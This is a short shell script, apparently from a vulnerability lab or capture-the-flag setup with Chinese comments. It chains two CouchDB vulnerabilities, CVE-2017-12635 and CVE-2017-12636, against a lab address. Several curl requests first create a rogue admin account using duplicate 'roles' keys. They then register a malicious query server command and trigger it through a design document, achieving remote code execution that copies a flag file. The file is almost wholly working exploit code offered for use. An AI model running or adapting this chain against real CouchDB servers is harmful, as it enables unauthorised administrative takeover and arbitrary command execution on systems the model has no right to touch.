#!/bin/sh
# couchdb01 — CVE-2017-12635 + 12636，在 dev01 内执行
# 命令执行后把 Flag 写入 CouchDB 容器的 /tmp/couch-flag，由宿主机脚本读取。
set -eu

S=$(date +%H%M%S)
U="hacker$S"
DB="vultest$S"
QS="cmd$S"

echo "[*] couchdb01: 重复 roles 创建管理员 $U，写入 query server $QS 并触发"

curl -sS -X PUT "http://10.92.30.30:5984/_users/org.couchdb.user:$U" \
  -H 'Content-Type: application/json' \
  --data "{\"type\":\"user\",\"name\":\"$U\",\"roles\":[\"_admin\"],\"roles\":[],\"password\":\"Hacker123!\"}" >/dev/null

curl -sS -X PUT -u "$U:Hacker123!" \
  "http://10.92.30.30:5984/_node/nonode@nohost/_config/query_servers/$QS" \
  --data-binary "\"cp /flag.txt /tmp/couch-flag\"" >/dev/null

curl -sS -X PUT -u "$U:Hacker123!" "http://10.92.30.30:5984/$DB" >/dev/null
curl -sS -X PUT -u "$U:Hacker123!" "http://10.92.30.30:5984/$DB/vul" \
  -H 'Content-Type: application/json' \
  -d '{"_id":"770895a97726d5ca6d70a22173005c7b"}' >/dev/null

# 设计文档写入会触发 query server；CouchDB 常返回 500，忽略 HTTP 状态。
curl -sS -X PUT -u "$U:Hacker123!" "http://10.92.30.30:5984/$DB/_design/vul" \
  -H 'Content-Type: application/json' \
  -d "{\"_id\":\"_design/test\",\"views\":{\"woyun\":{\"map\":\"\"}},\"language\":\"$QS\"}" >/dev/null || true

echo "[+] couchdb01 RCE 已触发，Flag 写入 /tmp/couch-flag"
